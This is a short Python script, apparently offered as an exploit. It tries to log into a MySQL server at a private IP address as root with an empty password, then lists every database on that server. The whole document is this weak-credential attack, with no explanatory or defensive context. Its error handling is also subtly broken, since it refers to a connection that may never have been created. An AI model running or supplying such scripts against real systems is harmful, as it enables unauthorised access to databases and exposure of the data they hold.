import mysql.connector
def exploit_weak_credentials():
    try:
        connection = mysql.connector.connect(
            host="192.168.1.10",
            user="root",
            password="",  # Empty password
            database="example_db"
        )
        print("Connected to the database!")
        cursor = connection.cursor()
        cursor.execute("SHOW DATABASES;")
        for db in cursor:
            print(db)
    except mysql.connector.Error as e:
        print(f"Failed to connect: {e}")
    finally:
        if connection.is_connected():
            connection.close()
exploit_weak_credentials()
